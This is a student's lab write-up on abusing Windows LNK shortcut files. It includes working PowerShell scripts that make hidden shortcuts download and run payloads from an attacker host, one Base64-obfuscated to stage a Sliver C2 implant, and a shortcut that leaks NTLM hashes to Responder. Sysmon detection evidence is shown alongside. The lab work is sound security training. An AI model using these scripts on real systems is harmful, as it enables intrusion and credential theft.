# A Man with No Face

> In this lab, I will explore how LNK files are used by attackers for initial access and privilege escalation. These malicious shortcut files can be embedded within phishing documents or delivered as attachments.

### Requirements
For this lab, I will be using my Ubuntu VM and my Kali VM, alongside the GOAD Windows VMs. I ensured Windows Defender was disabled.

## Creating an LNK File Downloader

For this task, I will be creating a malicious LNK file that will download and execute an external payload using **PowerShell commands**.

### Creating the Malicious LNK File

First, I will be creating a PowerShell script named `LNKDownloader.ps1` on my Windows 11 VM and copied the following script:

```
Create a PowerShell script named LNKDownloader.ps1 and copy this script to it:
$obj = New-Object -ComObject WScript.Shell
$link = $obj.CreateShortcut("C:\Users\vagrant\Desktop\PowerShell.lnk")
$link.WindowStyle = 7
$link.TargetPath = "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
$link.Arguments = "-ExecutionPolicy Bypass -NoProfile -WindowStyle Hidden -Command (New-Object System.Net.WebClient).DownloadFile('http://10.2.10.#:8889/ msgBox.exe','C:\Windows\Temp\msgbox.exe');Start-Process 'C:\Windows\Temp\msgbox.exe'"
$link.Save()
```

> I made sure to change the IP address to by my Kali VM!

### Setting Up the Attacker Environment

On my Kali system, I used the Messagebox executable that was shared in this lab:

<img width="603" height="101" alt="image" src="https://github.com/user-attachments/assets/6d361660-1e75-4876-b466-2d74fca6a9c8" />

I hosted the file using an HTTP server:

<img width="511" height="307" alt="image" src="https://github.com/user-attachments/assets/d37c5c8f-84fd-4d2d-b6d0-b097940c6ccd" />

### Executing the LNK File

On my Windows system, I ran `LNKDownloader.ps1` to create the LNK file. This also creates a shortcut file, `PowerShell.lnk`, on the Desktop:

<img width="949" height="367" alt="image" src="https://github.com/user-attachments/assets/6f2ab49d-df5e-4939-a8c2-793f23fb668a" />

I double-clicked on `PowerShell.lnk`, and something was executed!

<img width="298" height="178" alt="image" src="https://github.com/user-attachments/assets/8cb20ee8-f93d-4e19-9fc8-c884dd587854" />

I was able to find the process running via Process Hacker: 

<img width="649" height="459" alt="image" src="https://github.com/user-attachments/assets/f0ac68b8-3b78-4ec5-8f65-019fe59f10fa" />

I was also able to find activity in Sysmon Event Logs:

<img width="732" height="427" alt="image" src="https://github.com/user-attachments/assets/75d03f62-75e6-4510-82d5-904cb12433b5" />

<img width="803" height="331" alt="image" src="https://github.com/user-attachments/assets/b0f15fb7-b4ff-49ed-8ea5-d8e0dd123fdf" />

<img width="606" height="284" alt="image" src="https://github.com/user-attachments/assets/595d053b-3da9-45dd-b408-80e51e5e1f65" />

## Obfuscating LNK Payloads

Obfuscating scripts in Base64 format can help bypass detection. For this task, I will encode my payload and execute via an LNK file. I will also use my `implant.exe` that I generated using Sliver in a previous lab. The LNK file will act as a first stage downloader for my implant.

### Generating the Base64-Encoded PowerShell Payload

On my Windows 11 VM again, I generated a new PowerShell script named `genEncodedDownloader.ps1` and added the following script:

```
$payload = "(New-Object System.Net.WebClient).DownloadFile('http://10.2.10.116:8889/implant.exe','C:\Windows\Temp\implant.exe');Start-Process 'C:\Windows\Temp\implant.exe'"
$bytes = [System.Text.Encoding]::Unicode.GetBytes($payload)
$encoded = [Convert]::ToBase64String($bytes)
Write-Output $encoded
```

> Before continuing, I recreated my Sliver connection and session implant using my documentation from [Lab03.5](https://github.com/laurathomas-roy/SEC-440/wiki/Lab03:-Hold-the-Door,-Sliver-is-Coming!).

<img width="775" height="235" alt="image" src="https://github.com/user-attachments/assets/f8085d7e-ca11-464a-8a4e-c0ea3dc81f73" />

Now that I have obtained the Base64-encoded payload, I can go on to use that to create the LNK file.

### Creating the LNK File with Base64 Payload

I modified `LNKDownloader2.ps1` to use the encoded payload:

```
$obj = New-Object -ComObject WScript.Shell
$link = $obj.CreateShortcut("C:\Users\ltho\Desktop\ObfuscatedPowerShell.lnk")
$link.WindowStyle = 7
$link.TargetPath = "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
$link.Arguments = "-ExecutionPolicy Bypass -NoProfile -WindowStyle Hidden -EncodedCommand <BASE64_STRING_HERE>"
$link.Save()
```

After running, I double clicked on the `ObfuscatedPowerShell.lnk`:

<img width="133" height="111" alt="image" src="https://github.com/user-attachments/assets/de4777f5-7558-42f4-bd40-55e645f2fe00" />

<img width="1001" height="166" alt="image" src="https://github.com/user-attachments/assets/18ad7374-d2b9-4623-a415-978822fd1cad" />

As shown, my Sliver C2 session was initiated after clicking on the lnk file. As well as this, I can see the command being executed via PowerShell:

<img width="753" height="282" alt="image" src="https://github.com/user-attachments/assets/7406b3f8-b384-4b89-9b00-56ee7937e947" />

I can also see this command getting executed via PowerShell in Sysmon logs, showing the Base64 execution:

<img width="796" height="342" alt="image" src="https://github.com/user-attachments/assets/bf3db413-acfb-4d5e-b4e4-89309099d8a6" />

## Creating an LNK File NTLM Grabber

Attackers can use LNK files to force authentication grab NTLM hashes!

### Create the NTLM LNK File Generator

I created a PowerShell script named `lnk-ntlm.ps1` and added the following script:

```
$obj = New-object -comobject wscript.shell
$link = $obj.createshortcut("C:\Users\ltho\Desktop\ntlm.lnk")
$link.targetpath = "\\10.2.10.116\NTLM.docx"
$link.windowstyle = "1"
$link.IconLocation = "C:\Windows\SysWOW64\OneDrive.ico"
$link.Description = "NTLM Lnk File"
$link.save()
```

Running this script created a shortcut, `ntlm.ink`.

<img width="234" height="117" alt="image" src="https://github.com/user-attachments/assets/8b12b530-1f1c-4da3-b6d3-4386e1653647" />

### Capturing NTLM Hashes

On my Kali system, I installed `responder` onto my system. Once this was completed, I verified the download:

<img width="631" height="340" alt="image" src="https://github.com/user-attachments/assets/d22cbf99-4833-412a-9776-ac90fac67b0b" />

I started responder to start capturing NTLM hashes:

<img width="487" height="333" alt="image" src="https://github.com/user-attachments/assets/18d74d1c-259b-4368-8180-ecf45ad1ac2a" />

On my Windows VM, I clicked on `ntlm.lnk`, and was able to see captured NTLM hashes!

<img width="1258" height="149" alt="image" src="https://github.com/user-attachments/assets/5054ca85-0418-4f07-8615-0261a88ce543" />

Testing a user logon, I was able to capture another hash:

<img width="735" height="216" alt="image" src="https://github.com/user-attachments/assets/464772f0-375a-44a1-89a5-f2f054d01bc5" />

Looking into my Windows Event logs, I can see credential access:

<img width="1024" height="557" alt="image" src="https://github.com/user-attachments/assets/7cd7b4d6-7248-4768-b332-ba6611f0430c" />

<img width="1015" height="245" alt="image" src="https://github.com/user-attachments/assets/dc00ec86-9c84-4952-ba9a-bb80910253f0" />

<img width="1092" height="147" alt="image" src="https://github.com/user-attachments/assets/0dc1bc87-89ad-41ca-8eb2-1da8556f9ac9" />

**This concludes my work for this lab!**

### Reflection

This lab was fascinating to go through and I am incredibly glad everything went smoothly (knock on wood)! I learned a lot about .lnk files and how easily they can be taken advantage of. It was also really interesting to learn about command obfuscation via Base64-encoding, as I never realized this was a potential option for making threat execution more convoluted. In a real-world scenario, I believe that the utilization of a SIEM would support guidance in investigation and discovery of such threats, especially command execution.